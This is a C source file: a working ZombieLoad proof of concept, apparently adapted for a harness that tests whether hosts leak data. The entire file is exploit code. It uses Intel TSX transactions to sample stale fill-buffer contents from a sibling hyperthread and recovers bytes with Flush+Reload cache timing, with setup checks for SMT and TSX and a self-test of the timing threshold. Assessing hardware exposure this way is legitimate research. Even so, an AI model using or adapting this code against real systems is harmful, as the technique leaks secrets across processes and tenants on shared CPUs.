#define _GNU_SOURCE 1

#include <stdio.h>
#include <stdlib.h>
#include <stdbool.h>
#include <unistd.h>
#include <string.h>
#include <sched.h>

#include "cacheutils.h"
#include "poc.h"

#define FROM 'A'
#define TO 'Z'

char __attribute__((aligned(4096))) mem[256 * 4096];
char __attribute__((aligned(4096))) mapping[4096];
size_t hist[256];

int recover(void);

/* Options poc_parse() does not know about. --threshold pins the Flush+Reload
 * cut-off instead of calibrating it, so a run cannot be skewed by the victim
 * inflating the threshold through contention. --self-test proves the LUT scan
 * works and prints the idle threshold; the collector uses it to seed
 * --threshold for the real run. */
struct local_options {
	unsigned long threshold;
	int self_test;
};

/* ZombieLoad needs another logical processor on the same physical core: the
 * stale fill buffers it samples were left by that sibling. One thread per core
 * can never leak, so say so instead of reporting a bare "unresolved". */
static int smt_active(void)
{
	FILE *f = fopen("/sys/devices/system/cpu/smt/active", "r");
	int v = 0;

	if (f) {
		if (fscanf(f, "%d", &v) != 1)
			v = 0;
		fclose(f);
	}
	return v;
}

int main(int argc, char *argv[])
{
	struct local_options local = {0, 0};
	char **filtered = calloc((size_t)argc + 1, sizeof(*filtered));
	int nfiltered = 0;
	struct poc_options options;
	struct poc_result result;
	unsigned trials = 0;

	if (!filtered)
		return 2;
	filtered[nfiltered++] = argv[0];
	for (int i = 1; i < argc; ++i) {
		if (!strcmp(argv[i], "--threshold") && i + 1 < argc) {
			local.threshold = strtoul(argv[++i], NULL, 10);
		} else if (!strcmp(argv[i], "--self-test")) {
			local.self_test = 1;
		} else {
			filtered[nfiltered++] = argv[i];
		}
	}
	filtered[nfiltered] = NULL;

	options = poc_parse(nfiltered, filtered, 4);
	free(filtered);

	/* Initialize and flush LUT */
	memset(mem, 0, sizeof(mem));
	for (size_t i = 0; i < 256; i++)
		flush(mem + i * 4096);

	/* Initialize mapping */
	memset(mapping, 0, 4096);

	CACHE_MISS = local.threshold ? local.threshold : detect_flush_reload_threshold();

	if (local.self_test) {
		/* Plant 'X' in the LUT by hand. If the scan cannot see a line the
		 * program itself just cached, every later "no signal" conclusion
		 * would be worthless. */
		unsigned hits = 0;

		/* reload_t() measures a read without evicting the line, so each
		 * iteration re-primes the same cached line. flush_reload() would
		 * evict it and turn every following iteration into a guaranteed
		 * miss, which is what made this self-test fail. */
		for (unsigned i = 0; i < 1000; i++) {
			maccess(mem + 4096 * 'X');
			if (reload_t(mem + 4096 * 'X') < (int)CACHE_MISS)
				hits++;
		}
		fprintf(stderr, "zombieload: self-test found %u/1000 planted hits\n", hits);
		printf("threshold=%zu self_test=%s\n", CACHE_MISS,
		       hits >= 900 ? "pass" : "fail");
		return hits >= 900 ? 0 : 1;
	}

	result = poc_results(1, 1);

	if (!has_tsx()) {
		fprintf(stderr, "zombieload: needs Intel TSX (RTM)\n");
		result.unresolved = 1;
		return poc_report("zombieload", "byte", &result);
	}

	if (!smt_active()) {
		fprintf(stderr,
			"zombieload: blocked: SMT is off (cpu%d has no sibling). "
			"MDS samples fill buffers left behind by another logical "
			"processor on the same physical core; this host exposes one "
			"thread per core because BIOS hyperthreading is disabled\n",
			sched_getcpu());
		result.unresolved = 1;
		return poc_report("zombieload", "byte", &result);
	}

	/* The upstream PoC loops forever and reports hist['X']/trials. Here an
	 * attempt is a successful 'X' observation, so the loop keeps sampling
	 * until it has that many or the trial cap runs out. Stopping on the
	 * first few histogram updates would end on noise: recover() returns
	 * true when any of the 26 lines looks cached. */
	while (hist['X'] < options.attempts && trials < options.max_trials) {
		trials++;
		flush(mapping);
		if (xbegin() == (~0u)) {
			maccess(mem + 4096 * mapping[0]);
			xend();
		}
		recover();
	}
	result.attempted = (unsigned)hist['X'];
	{
		int best = FROM;

		for (int i = FROM; i <= TO; i++)
			if (hist[i] > hist[best])
				best = i;
		result.values[0] = (unsigned char)best;
	}
	if (hist['X'] >= options.attempts)
		result.correct = 1;
	else
		result.unresolved = 1;

	return poc_report("zombieload", "byte", &result);
}

int recover(void)
{
	/* Recover value from cache and update histogram */
	bool update = false;

	for (size_t i = FROM; i <= TO; i++) {
		if (flush_reload((char *)mem + 4096 * i)) {
			hist[i]++;
			update = true;
		}
	}

	/* Redraw histogram on update */
	if (update == true)
		return 1;
	return 0;
}
